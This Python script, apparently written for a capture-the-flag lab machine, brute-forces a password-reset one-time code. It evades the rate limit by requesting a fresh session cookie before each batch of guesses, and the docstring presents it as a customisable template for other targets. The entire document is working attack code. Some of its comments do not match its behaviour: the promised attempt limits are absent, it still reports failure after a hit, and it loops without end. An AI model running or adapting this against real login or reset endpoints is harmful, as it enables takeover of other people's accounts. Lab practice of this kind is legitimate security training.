#!/usr/bin/env python3
"""
OTP rotation brute-forcer template.

Strategy:
- For each "session":
  1. POST the email to the reset endpoint to get a fresh PHPSESSID and Rate-Limit headers.
  2. Submit up to attempts_per_session OTP guesses using that session.
  3. If not successful, discard session and repeat (creates a new PHPSESSID).
- Stop when success is detected or max_total_attempts is reached.

Customize:
- TARGET_HOST, EMAIL, wordlist (otp_list) and success detection logic below.
"""

import requests

machine_ip = "10.10.234.16"

RESET_URL = "http://" + machine_ip + ":1337/reset_password.php"
TARGET_EMAIL = "tester@hammer.thm"

# Known failure indicators
FAILURE_STRINGS = [
    "Invalid or expired recovery code!",
    "Rate limit exceeded. Please try again later."
]

HEADERS = {
    "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:102.0) Gecko/20100101 Firefox/102.0",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "Content-Type": "application/x-www-form-urlencoded",
    "Origin": "http://" + machine_ip + ":1337",
    "Connection": "close",
    "Referer": RESET_URL,
}

otp_list = ["1337", "0000", "1234", "1111", "9999", "1458", "8168", "2496"]

notFound = True


def request_reset(session):
    """Send initial email request to trigger OTP and get PHPSESSID."""
    data = {"email": TARGET_EMAIL}
    r = session.post(RESET_URL, data=data, headers=HEADERS, allow_redirects=False)
    return r


def submit_otp(session, otp):
    """Submit OTP attempt."""
    data = {"recovery_code": otp, "s": "155"}
    r = session.post(RESET_URL, data=data, headers=HEADERS)
    return r


def is_failure(response):
    """Check if response contains known failure markers."""
    for marker in FAILURE_STRINGS:
        if marker in response.text:
            return True
    return False


def brute_force_otps():
    global notFound # <-- Added this line to correctly access the global variable

    session = requests.Session()
    # Step 1: trigger reset (get fresh PHPSESSID)
    reset_resp = request_reset(session)
    phpsessid = session.cookies.get("PHPSESSID", "")
    
    print(f"[+] Trying OTPs with session {phpsessid}")

    for otp in otp_list:
        # Step 2: submit OTP
        otp_resp = submit_otp(session, otp)

        if is_failure(otp_resp):
            print(f"[-] Failed OTP {otp} session {phpsessid}")
            continue

        # If we’re here, it’s *not* a known failure page
        print(f"[!!!] POSSIBLE SUCCESS with phpsessid {phpsessid}")
        print("Response headers:", otp_resp.headers)
        print("Session cookies:", session.cookies.get_dict())
        print("First 200 chars of response:", otp_resp.text[:200])
        notFound = False
        break
    print(f"Bruteforce finished for session {phpsessid}. No success found.")


if __name__ == "__main__":
    while(notFound):
        brute_force_otps()
